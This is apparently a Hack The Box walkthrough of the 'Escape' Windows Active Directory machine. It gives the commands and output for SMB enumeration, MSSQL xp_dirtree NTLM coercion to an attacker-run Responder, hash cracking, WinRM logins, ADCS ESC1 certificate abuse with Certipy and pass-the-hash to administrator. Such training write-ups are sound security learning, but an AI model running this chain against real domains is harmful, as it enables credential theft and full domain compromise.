# Escape

[Machine link](https://app.hackthebox.com/machines/Escape)

![Machine Badge](https://img.shields.io/badge/Machine-Escape-yellow)
![OS](https://img.shields.io/badge/OS-Windows-blue)
![Difficulty](https://img.shields.io/badge/Difficulty-Medium-yellow)

| Property         | Value                                                                                                                  |
| ---------------- | ---------------------------------------------------------------------------------------------------------------------- |
| **OS**           | Windows                                                                                                                |
| **Difficulty**   | Medium                                                                                                                 |
| **Release Date** | 2023-02-25                                                                                                             |
| **Retire Date**  | 2023-06-17                                                                                                             |
| **IP**           | `10.129.9.86`                                                                                                          |
| **Techniques**   | SMB guest share enumeration, MSSQL `xp_dirtree` NTLM coercion (`Responder`), NTLMv2 cracking (`hashcat`), WinRM (`evil-winrm`), ADCS `ESC1` (`Certify` / `Certipy`), Pass-the-Hash |
| **Tags**         | `#windows` `#activedirectory` `#smb` `#mssql` `#ntlm-coercion` `#responder` `#hashcat` `#winrm` `#adcs` `#esc1` `#pth` |

---

## Summary

**Escape** is a Medium difficulty Windows Active Directory machine. Guest access to the SMB `Public` share exposes a PDF containing temporary MSSQL credentials. Using `xp_dirtree`, we coerce the MSSQL service account to authenticate to us and capture its NTLMv2 hash with Responder; the hash is crackable with hashcat. With those credentials we gain WinRM access, where an SQL error log reveals the password for `ryan.cooper`. Enumerating AD CS shows that the `UserAuthentication` certificate template is vulnerable to ESC1: `Domain Users` can enroll and supply an arbitrary subject, so we request a certificate for `administrator@sequel.htb`, obtain the administrator's NTLM hash via Certipy, and finish with a pass-the-hash WinRM session.

---

## Enumeration

### Nmap Scan

```console
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-30 09:28 +0100
Nmap scan report for 10.129.9.86
Host is up (0.17s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE           VERSION
53/tcp   open  domain            Simple DNS Plus
88/tcp   open  kerberos-sec      Microsoft Windows Kerberos (server time: 2026-12-30 16:29:10Z)
135/tcp  open  msrpc             Microsoft Windows RPC
139/tcp  open  netbios-ssn       Microsoft Windows netbios-ssn
389/tcp  open  ldap              Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc.sequel.htb, DNS:sequel.htb, DNS:sequel
| Not valid before: 2024-01-18T23:03:57
|_Not valid after:  2074-01-05T23:03:57
|_ssl-date: 2026-12-30T16:31:36+00:00; +7h59m58s from scanner time.
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap          Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc.sequel.htb, DNS:sequel.htb, DNS:sequel
| Not valid before: 2024-01-18T23:03:57
|_Not valid after:  2074-01-05T23:03:57
1433/tcp open  ms-sql-s          Microsoft SQL Server 2019 15.00.2000
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-12-30T16:21:54
|_Not valid after:  2056-12-30T16:21:54
|_ssl-date: 2026-12-30T16:31:36+00:00; +7h59m58s from scanner time.
3268/tcp open  ldap              Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc.sequel.htb, DNS:sequel.htb, DNS:sequel
| Not valid before: 2024-01-18T23:03:57
|_Not valid after:  2074-01-05T23:03:57
3269/tcp open  globalcatLDAPssl?
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc.sequel.htb, DNS:sequel.htb, DNS:sequel
| Not valid before: 2024-01-18T23:03:57
|_Not valid after:  2074-01-05T23:03:57
5985/tcp open  http              Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

```console
❯ echo "10.129.9.86 sequel.htb" | sudo tee -a /etc/hosts
10.129.9.86 sequel.htb
```

### Task 1

**What is the domain name for Escape as enumerated from the LDAP service?**

**ans:** `sequel.htb`

### Task 2

**What is the name of the non-standard SMB share on Escape?**

```console
❯ smbclient -L sequel.htb
Password for [WORKGROUP\dreamer]:

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share
        Public          Disk
        SYSVOL          Disk      Logon server share
```

**ans:** `Public`

### Task 3

**What is the password for the PublicUser on MSSQL?**

```console
❯ smbclient \\\\sequel.htb\\Public
Password for [WORKGROUP\dreamer]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sat Nov 19 12:51:25 2022
  ..                                  D        0  Sat Nov 19 12:51:25 2022
  SQL Server Procedures.pdf           A    49551  Fri Nov 18 14:39:43 2022

                5184255 blocks of size 4096. 1467409 blocks available
smb: \> get "SQL Server Procedures.pdf"
getting file \SQL Server Procedures.pdf of size 49551 as SQL Server Procedures.pdf (37.5 KiloBytes/sec) (average 37.5 KiloBytes/sec)
```

```console
❯ ls 'SQL Server Procedures.pdf'
```

On opening the PDF, under **Bonus**, we find the credentials `PublicUser` and `GuestUserCantWrite1`.

**ans:** `GuestUserCantWrite1`

### Task 4

**What user is the MSSQL instance running as?**

I log in to MSSQL with the newly found credentials:

```console
❯ mssqlclient.py PublicUser:GuestUserCantWrite1@10.129.9.86
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC\SQLMOCK): Line 1: Changed database context to 'master'.
[*] INFO(DC\SQLMOCK): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
[!] Press help for extra shell commands
SQL (PublicUser  guest@master)>

SQL (PublicUser  guest@master)> help

    lcd {path}                 - changes the current local directory to {path}
    exit                       - terminates the server process (and this session)
    enable_xp_cmdshell         - you know what it means
    disable_xp_cmdshell        - you know what it means
    enum_db                    - enum databases
    enum_links                 - enum linked servers
    enum_impersonate           - check logins that can be impersonated
    enum_logins                - enum login users
    enum_users                 - enum current db users
    enum_owner                 - enum db owner
    exec_as_user {user}        - impersonate with execute as user
    exec_as_login {login}      - impersonate with execute as login
    xp_cmdshell {cmd}          - executes cmd using xp_cmdshell
    xp_dirtree {path}          - executes xp_dirtree on the path
    sp_start_job {cmd}         - executes cmd using the sql server agent (blind)
    use_link {link}            - linked server to use (set use_link localhost to go back to local or use_link .. to get back one step)
    ! {cmd}                    - executes a local shell cmd
    upload {from} {to}         - uploads file {from} to the SQLServer host {to}
    download {from} {to}       - downloads file from the SQLServer host {from} to {to}
    show_query                 - show query
    mask_query                 - mask query

SQL (PublicUser  guest@master)> enum_db
name     is_trustworthy_on
------   -----------------
master                   0
tempdb                   0
model                    0
msdb                     1
SQL (PublicUser  guest@master)> enum_owner
Database   Owner
--------   -----
master     sa
tempdb     sa
model      sa
msdb       sa
SQL (PublicUser  guest@master)> enum_users
UserName             RoleName   LoginName   DefDBName   DefSchemaName       UserID     SID
------------------   --------   ---------   ---------   -------------   ----------   -----
dbo                  db_owner   sa          master      dbo             b'1         '   b'01'
guest                public     NULL        NULL        guest           b'2         '   b'00'
INFORMATION_SCHEMA   public     NULL        NULL        NULL            b'3         '    NULL
sys                  public     NULL        NULL        NULL            b'4         '    NULL
SQL (PublicUser  guest@master)> xp_dirtree \\10.10.15.70\test
subdirectory   depth   file
------------   -----   ----
```

```console
❯ sudo responder -I tun0
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|
[+] Listening for events...

[SMB] NTLMv2-SSP Client   : 10.129.9.86
[SMB] NTLMv2-SSP Username : sequel\sql_svc
[SMB] NTLMv2-SSP Hash     : sql_svc::sequel:2ae4945343283109:5E9ED32A95F801883F43B9AC63D5F6E2:0101000000000000800F1FBB5598DD01C73C605FF02F303700000000020008004A00500043004D0001001E00570049004E002D0033004B0044003700300048004600560048004A004C0004003400570049004E002D0033004B0044003700300048004600560048004A004C002E004A00500043004D002E004C004F00430041004C00030014004A00500043004D002E004C004F00430041004C00050014004A00500043004D002E004C004F00430041004C0007000800800F1FBB5598DD0106000400020000000800300030000000000000000000000000300000CBFA125EEE1B963FAB049A400E11896BC2FA71609C65F4CD29C787E4740F66390A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310035002E00370030000000000000000000
```

**ans:** `sql_svc`

### Task 5

Then crack the hash with hashcat:

```console
❯ nvim sequel.hash

hashcat sequel.hash /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode
Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

SQL_SVC::sequel:2ae4945343283109:5e9ed32a95f801883f43b9ac63d5f6e2:0101000000000000800f1fbb5598dd01c73c605ff02f303700000000020008004a00500043004d0001001e00570049004e002d0033004b0044003700300048004600560048004a004c0004003400570049004e002d0033004b0044003700300048004600560048004a004c002e004a00500043004d002e004c004f00430041004c00030014004a00500043004d002e004c004f00430041004c00050014004a00500043004d002e004c004f00430041004c0007000800800f1fbb5598dd0106000400020000000800300030000000000000000000000000300000cbfa125eee1b963fab049a400e11896bc2fa71609c65f4cd29c787e4740f66390a001000000000000000000000000000000000000900200063006900660073002f00310030002e00310030002e00310035002e00370030000000000000000000:REGGIE1234ronnie
```

**ans:** `REGGIE1234ronnie`

### Task 6

**What is the Ryan.Cooper user's password?**

I log in with evil-winrm using sql_svc's credentials:

```console
❯ evil-winrm -i 10.129.9.86 -u sql_svc -p REGGIE1234ronnie

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\sql_svc\Documents> cd ..
*Evil-WinRM* PS C:\Users\sql_svc> cd Desktop
*Evil-WinRM* PS C:\Users\sql_svc\Desktop> ls
*Evil-WinRM* PS C:\Users\sql_svc\Desktop> cd ../..
*Evil-WinRM* PS C:\Users> cd ..
*Evil-WinRM* PS C:\> dir


    Directory: C:\


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----         2/1/2023   8:15 PM                PerfLogs
d-r---         2/6/2023  12:08 PM                Program Files
d-----       11/19/2022   3:51 AM                Program Files (x86)
d-----       11/19/2022   3:51 AM                Public
d-----         2/1/2023   1:02 PM                SQLServer
d-r---         2/1/2023   1:55 PM                Users
d-----         2/6/2023   7:21 AM                Windows


*Evil-WinRM* PS C:\> cd SQLServer
*Evil-WinRM* PS C:\SQLServer> dir


    Directory: C:\SQLServer


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----         2/7/2023   8:06 AM                Logs
d-----       11/18/2022   1:37 PM                SQLEXPR_2019
-a----       11/18/2022   1:35 PM        6379936 sqlexpress.exe
-a----       11/18/2022   1:36 PM      268090448 SQLEXPR_x64_ENU.exe


*Evil-WinRM* PS C:\SQLServer> cd Logs
*Evil-WinRM* PS C:\SQLServer\Logs> dir


    Directory: C:\SQLServer\Logs


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         2/7/2023   8:06 AM          27608 ERRORLOG.BAK


*Evil-WinRM* PS C:\SQLServer\Logs> type ERRORLOG.BAK
[output truncated]
2022-11-18 13:43:07.44 Logon       Logon failed for user 'sequel.htb\Ryan.Cooper'. Reason: Password did not match that for the login provided. [CLIENT: 127.0.0.1]
2022-11-18 13:43:07.48 Logon       Error: 18456, Severity: 14, State: 8.
2022-11-18 13:43:07.48 Logon       Logon failed for user 'NuclearMosquito3'. Reason: Password did not match that for the login provided. [CLIENT: 127.0.0.1]
[output truncated]
```

**ans:** `NuclearMosquito3`

### Task 7: User Flag

**Submit the flag located on the Ryan.Cooper user's desktop.**

Now I log out and log in as Ryan:

```console
❯ evil-winrm -i 10.129.9.86 -u Ryan.Cooper -p NuclearMosquito3

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\Ryan.Cooper\Documents> cd ..
*Evil-WinRM* PS C:\Users\Ryan.Cooper> cd Desktop
*Evil-WinRM* PS C:\Users\Ryan.Cooper\Desktop> dir


    Directory: C:\Users\Ryan.Cooper\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/30/2026  11:01 AM             34 user.txt


*Evil-WinRM* PS C:\Users\Ryan.Cooper\Desktop> type user.txt
0af3…ab5b
```

### Task 8

**What is the name of the vulnerable ADCS template on Escape?**

ADCS stands for Active Directory Certificate Services, and we use `Certify`, downloaded from `https://github.com/Flangvik/SharpCollection/blob/master/NetFramework_4.7_Any/Certify.exe`:

```console
*Evil-WinRM* PS C:\Users\Ryan.Cooper\Desktop> .\certify.exe enum-cas

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate authorities
[*] Using the search base 'CN=Configuration,DC=sequel,DC=htb'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Root CAs

    Cert SubjectName              : CN=sequel-DC-CA, DC=sequel, DC=htb
    Cert Thumbprint               : A263EA89CAFE503BB33513E359747FD262F91A56
    Cert Serial                   : 1EF2FA9A7E6EADAD4F5382F4CE283101
    Cert Start Date               : 11/18/2022 12:58:46 PM
    Cert End Date                 : 11/18/2121 1:08:46 PM
    Cert Chain                    : CN=sequel-DC-CA,DC=sequel,DC=htb

[*] NTAuthCertificates - Certificates that enable authentication:

    Cert SubjectName              : CN=sequel-DC-CA, DC=sequel, DC=htb
    Cert Thumbprint               : A263EA89CAFE503BB33513E359747FD262F91A56
    Cert Serial                   : 1EF2FA9A7E6EADAD4F5382F4CE283101
    Cert Start Date               : 11/18/2022 12:58:46 PM
    Cert End Date                 : 11/18/2121 1:08:46 PM
    Cert Chain                    : CN=sequel-DC-CA,DC=sequel,DC=htb

[output truncated]
    Enabled Certificate Templates:
        UserAuthentication
        DirectoryEmailReplication
        DomainControllerAuthentication
        KerberosAuthentication
        EFSRecovery
        EFS
        DomainController
        WebServer
        Machine
        User
        SubCA
        Administrator

Certify completed in 00:00:42.3978807

.\certify.exe enum-templates
Permissions
      Enrollment Permissions
        Enrollment Rights           : sequel\Domain Admins               S-1-5-21-4078382237-1492182817-2568127209-512
                                      sequel\Domain Users                S-1-5-21-4078382237-1492182817-2568127209-513
                                      sequel\Enterprise Admins           S-1-5-21-4078382237-1492182817-2568127209-519
```

`sequel\Domain Users` has Enrollment Rights for the template.

I use `certipy` to exploit it, installed from `https://github.com/ly4k/Certipy/wiki/04-%E2%80%90-Installation`:

```console
❯ certipy find -u ryan.cooper -p NuclearMosquito3 -target sequel.htb -text -stdout -vulnerable
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: sequel.htb.
[!] Use -debug to print a stacktrace
[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 15 issuance policies
[*] Found 0 OIDs linked to templates
[!] DNS resolution failed: The DNS query name does not exist: dc.sequel.htb.
[!] Use -debug to print a stacktrace
[!] Failed to resolve: dc.sequel.htb
[*] Retrieving CA configuration for 'sequel-DC-CA' via RRP
[-] Failed to connect to remote registry: [Errno Connection error (dc.sequel.htb:445)] [Errno -2] Name or service not known
[-] Use -debug to print a stacktrace
[!] Failed to get CA configuration for 'sequel-DC-CA' via RRP: 'NoneType' object has no attribute 'request'
[!] Use -debug to print a stacktrace
[!] Could not retrieve configuration for 'sequel-DC-CA'
[*] Checking web enrollment for CA 'sequel-DC-CA' @ 'dc.sequel.htb'
[!] DNS resolution failed: The DNS query name does not exist: dc.sequel.htb.
[!] Use -debug to print a stacktrace
[!] Failed to resolve: dc.sequel.htb
[!] Error checking web enrollment: [Errno -2] Name or service not known
[!] Use -debug to print a stacktrace
[!] DNS resolution failed: The DNS query name does not exist: dc.sequel.htb.
[!] Use -debug to print a stacktrace
[!] Failed to resolve: dc.sequel.htb
[!] Error checking web enrollment: [Errno -2] Name or service not known
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : sequel-DC-CA
    DNS Name                            : dc.sequel.htb
    Certificate Subject                 : CN=sequel-DC-CA, DC=sequel, DC=htb
    Certificate Serial Number           : 1EF2FA9A7E6EADAD4F5382F4CE283101
    Certificate Validity Start          : 2022-11-18 20:58:46+00:00
    Certificate Validity End            : 2121-11-18 21:08:46+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Unknown
    Request Disposition                 : Unknown
    Enforce Encryption for Requests     : Unknown
    Active Policy                       : Unknown
    Disabled Extensions                 : Unknown
Certificate Templates
  0
    Template Name                       : UserAuthentication
    Display Name                        : UserAuthentication
    Certificate Authorities             : sequel-DC-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 10 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2022-11-18T21:10:22+00:00
    Template Last Modified              : 2024-01-19T00:26:38+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Domain Users
                                          SEQUEL.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : SEQUEL.HTB\Administrator
        Full Control Principals         : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
        Write Owner Principals          : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
        Write Dacl Principals           : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
        Write Property Enroll           : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Domain Users
                                          SEQUEL.HTB\Enterprise Admins
    [+] User Enrollable Principals      : SEQUEL.HTB\Domain Users
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
```

**ans:** `UserAuthentication`

### Task 9

**What is the administrator user's NTLM hash?**

```console
❯ certipy req -u ryan.cooper -p NuclearMosquito3 -target sequel.htb -upn administrator@sequel.htb -ca sequel-dc-ca -template UserAuthentication
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: sequel.htb.
[!] Use -debug to print a stacktrace
[*] Requesting certificate via RPC
[*] Request ID is 20
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@sequel.htb'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
❯ certipy auth -pfx administrator.pfx -dc-ip 10.129.9.86 -domain sequel.htb
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@sequel.htb'
[*] Using principal: 'administrator@sequel.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@sequel.htb': aad3b435b51404eeaad3b435b51404ee:a52f78e4c751e5f5e17e1e9f3e58f4ee
```

**ans:** `a52f78e4c751e5f5e17e1e9f3e58f4ee`

### Task 10: Root Flag

Now I log in with the hash via pass-the-hash:

```console
❯ evil-winrm -i sequel.htb -u administrator -H a52f78e4c751e5f5e17e1e9f3e58f4ee

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..
*Evil-WinRM* PS C:\Users\Administrator> cd Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/30/2026  11:01 AM             34 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
f4db…0f8f
```
